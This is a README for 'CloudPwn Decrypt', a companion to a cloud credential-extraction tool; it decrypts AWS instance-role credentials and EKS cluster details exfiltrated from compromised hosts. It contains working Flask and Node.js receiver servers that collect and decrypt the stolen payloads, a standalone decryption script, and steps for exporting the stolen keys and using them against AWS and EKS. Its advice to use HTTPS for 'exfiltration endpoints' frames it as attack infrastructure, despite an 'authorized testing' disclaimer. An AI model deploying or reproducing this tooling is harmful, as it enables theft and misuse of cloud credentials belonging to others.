# CloudPwn Decrypt

Companion decryption tool for CloudPwn. Decrypts exfiltrated cloud credentials and metadata that were encrypted with AES-256-GCM.

## Features

- 🔓 Decrypt AES-256-GCM encrypted data
- 📋 Pretty-print decrypted JSON
- 💾 Save decrypted data to file
- 🎯 Automatically extract and display AWS credentials
- ☸️ Display EKS token commands when applicable

## Installation

### Prerequisites

- Rust toolchain (1.70+)
- cargo

### Build

```bash
cargo build --release
```

The binary will be located at `target/release/cloudpwn-decrypt`

## Dependencies

Add to your `Cargo.toml`:

```toml
[package]
name = "cloudpwn-decrypt"
version = "0.1.0"
edition = "2021"

[dependencies]
clap = { version = "4.5", features = ["derive"] }
serde = { version = "1.0", features = ["derive"] }
serde_json = "1.0"
aes-gcm = "0.10"
sha2 = "0.10"
base64 = "0.22"
```

## Usage

### Basic Decryption (stdout)

```bash
./cloudpwn-decrypt -i encrypted_data.json -p MySecretPass123
```

**Output:**

```json
{
  "hostname": "ip-10-0-1-123.ec2.internal",
  "iam_info": "{\"InstanceProfileArn\": \"arn:aws:iam::123456789012:instance-profile/MyRole\"}",
  "role_name": "MyRole",
  "credentials": {
    "AccessKeyId": "ASIA...",
    "SecretAccessKey": "...",
    "Token": "...",
    "Expiration": "2025-11-15T12:00:00Z",
    "Code": "Success",
    "LastUpdated": "2025-11-14T10:00:00Z",
    "Type": "AWS-HMAC"
  },
  "cluster_name": "my-eks-cluster",
  "api_server": "https://ABC123.gr7.us-east-1.eks.amazonaws.com"
}

=== AWS Credentials ===
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

=== EKS Token ===
aws eks get-token --cluster-name my-eks-cluster
```

### Save to File

```bash
./cloudpwn-decrypt -i encrypted_data.json -p MySecretPass123 -o decrypted.json
```

**Output:**

```
Decrypted data written to: decrypted.json

=== AWS Credentials ===
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

=== EKS Token ===
aws eks get-token --cluster-name my-eks-cluster
```

### Use Credentials Directly

Copy and paste the export commands:

```bash
# Decrypt and view
./cloudpwn-decrypt -i encrypted_data.json -p MySecretPass123

# Copy the export commands and run them
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

# Verify identity
aws sts get-caller-identity

# Get EKS token if applicable
aws eks get-token --cluster-name my-eks-cluster
```

## Input Format

The tool expects a JSON file with the following structure:

```json
{
  "nonce": "base64_encoded_12_byte_nonce",
  "ciphertext": "base64_encoded_encrypted_data"
}
```

This is the exact format produced by CloudPwn's `--server` option.

## Server-Side Decryption

### Automatic Decryption on Server Receipt

**Python Flask Example:**

```python
from flask import Flask, request, jsonify
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from hashlib import sha256
import base64
import json
from datetime import datetime

app = Flask(__name__)

PASSWORD = "MySecretPass123"  # Store securely in production!

def decrypt_data(nonce_b64, ciphertext_b64, password):
    # Derive key from password (same as Rust)
    key = sha256(password.encode()).digest()

    # Decode base64
    nonce = base64.b64decode(nonce_b64)
    ciphertext = base64.b64decode(ciphertext_b64)

    # Decrypt with AES-256-GCM
    aesgcm = AESGCM(key)
    plaintext = aesgcm.decrypt(nonce, ciphertext, None)

    return json.loads(plaintext.decode())

@app.route('/datas', methods=['POST'])
def receive_data():
    encrypted = request.json
    timestamp = datetime.now().isoformat().replace(':', '-').replace('.', '-')

    # Save encrypted version
    with open(f'encrypted_{timestamp}.json', 'w') as f:
        json.dump(encrypted, f, indent=2)

    try:
        # Decrypt
        decrypted = decrypt_data(
            encrypted['nonce'],
            encrypted['ciphertext'],
            PASSWORD
        )

        # Save decrypted version
        with open(f'decrypted_{timestamp}.json', 'w') as f:
            json.dump(decrypted, f, indent=2)

        print(f'[+] Received and decrypted data from: {decrypted.get("hostname", "unknown")}')
        print(f'    Role: {decrypted.get("role_name", "N/A")}')
        print(f'    Cluster: {decrypted.get("cluster_name", "N/A")}')

        return jsonify({'status': 'ok', 'decrypted': True})
    except Exception as e:
        print(f'[-] Decryption failed: {e}')
        return jsonify({'status': 'error', 'message': str(e)}), 400

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

**Node.js Example:**

```javascript
const express = require("express");
const crypto = require("crypto");
const fs = require("fs");

const app = express();
app.use(express.json());

const PASSWORD = "MySecretPass123";

function decryptData(nonceB64, ciphertextB64, password) {
  // Derive key from password using SHA-256
  const key = crypto.createHash("sha256").update(password).digest();

  // Decode base64
  const nonce = Buffer.from(nonceB64, "base64");
  const ciphertext = Buffer.from(ciphertextB64, "base64");

  // Extract auth tag (last 16 bytes for GCM)
  const authTag = ciphertext.slice(-16);
  const encrypted = ciphertext.slice(0, -16);

  // Decrypt with AES-256-GCM
  const decipher = crypto.createDecipheriv("aes-256-gcm", key, nonce);
  decipher.setAuthTag(authTag);

  let decrypted = decipher.update(encrypted);
  decrypted = Buffer.concat([decrypted, decipher.final()]);

  return JSON.parse(decrypted.toString());
}

app.post("/datas", (req, res) => {
  const timestamp = new Date().toISOString().replace(/[:.]/g, "-");

  // Save encrypted
  fs.writeFileSync(
    `encrypted_${timestamp}.json`,
    JSON.stringify(req.body, null, 2)
  );

  try {
    // Decrypt
    const decrypted = decryptData(
      req.body.nonce,
      req.body.ciphertext,
      PASSWORD
    );

    // Save decrypted
    fs.writeFileSync(
      `decrypted_${timestamp}.json`,
      JSON.stringify(decrypted, null, 2)
    );

    console.log(
      `[+] Received and decrypted data from: ${decrypted.hostname || "unknown"}`
    );
    console.log(`    Role: ${decrypted.role_name || "N/A"}`);
    console.log(`    Cluster: ${decrypted.cluster_name || "N/A"}`);

    res.json({ status: "ok", decrypted: true });
  } catch (e) {
    console.log(`[-] Decryption failed: ${e.message}`);
    res.status(400).json({ status: "error", message: e.message });
  }
});

app.listen(8080, () => {
  console.log("Server listening on port 8080");
});
```

## Command Line Options

```
Options:
  -i, --input <INPUT>        Input file containing encrypted JSON
  -p, --password <PASSWORD>  Password used for decryption
  -o, --output <OUTPUT>      Output file (optional, defaults to stdout)
  -h, --help                Print help
  -V, --version             Print version
```

## Encryption Details

- **Algorithm**: AES-256-GCM (Galois/Counter Mode)
- **Key Size**: 256 bits (32 bytes)
- **Key Derivation**: SHA-256 hash of password
- **Nonce Size**: 96 bits (12 bytes)
- **Authentication**: Built-in with GCM (no separate HMAC needed)

### Why AES-256-GCM?

- **Authenticated Encryption**: Provides both confidentiality and integrity
- **Industry Standard**: Widely used and well-vetted
- **Performance**: Hardware acceleration available on most CPUs
- **Cross-Platform**: Easy to implement in any language

## Error Messages

### Wrong Password

```
Error: Decryption failed: aead::Error. Wrong password?
```

### Invalid JSON

```
Error parsing JSON: expected value at line 1 column 1
```

### Corrupted Data

```
Error: Invalid nonce length: expected 12 bytes, got 16
```

## Python Standalone Decryption Script

```python
#!/usr/bin/env python3
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from hashlib import sha256
import base64
import json
import sys

def decrypt_file(filename, password):
    # Read encrypted file
    with open(filename, 'r') as f:
        encrypted = json.load(f)

    # Derive key from password
    key = sha256(password.encode()).digest()

    # Decode base64
    nonce = base64.b64decode(encrypted['nonce'])
    ciphertext = base64.b64decode(encrypted['ciphertext'])

    # Decrypt
    aesgcm = AESGCM(key)
    plaintext = aesgcm.decrypt(nonce, ciphertext, None)

    return json.loads(plaintext.decode())

if __name__ == '__main__':
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <encrypted_file.json> <password>")
        sys.exit(1)

    try:
        data = decrypt_file(sys.argv[1], sys.argv[2])
        print(json.dumps(data, indent=2))

        # Print credentials
        print("\n=== AWS Credentials ===")
        creds = data['credentials']
        print(f"export AWS_ACCESS_KEY_ID={creds['AccessKeyId']}")
        print(f"export AWS_SECRET_ACCESS_KEY={creds['SecretAccessKey']}")
        print(f"export AWS_SESSION_TOKEN={creds['Token']}")

        if data.get('cluster_name'):
            print("\n=== EKS Token ===")
            print(f"aws eks get-token --cluster-name {data['cluster_name']}")

    except Exception as e:
        print(f"Error: {e}", file=sys.stderr)
        sys.exit(1)
```

**Installation:**

```bash
pip install cryptography
```

**Usage:**

```bash
python3 decrypt.py encrypted_data.json MySecretPass123
```

## Security Considerations

⚠️ **Transport Security**

- Always use HTTPS for exfiltration endpoints
- Validate SSL certificates

## Troubleshooting

### Decryption Fails with Valid Password

Check that:

1. The encrypted file is valid JSON
2. Both `nonce` and `ciphertext` fields are present
3. The file hasn't been corrupted during transfer
4. You're using the exact same password (case-sensitive)

### Performance Issues

Large payloads (>1MB) may take longer. This is normal for cryptographic operations.

## License

This tool is provided for educational and authorized security testing purposes only.

## See Also

- [CloudPwn](https://github.com/shoxxdj/cloudpwn) - Main credential extraction tool
- [AES-GCM Specification](https://csrc.nist.gov/publications/detail/sp/800-38d/final)
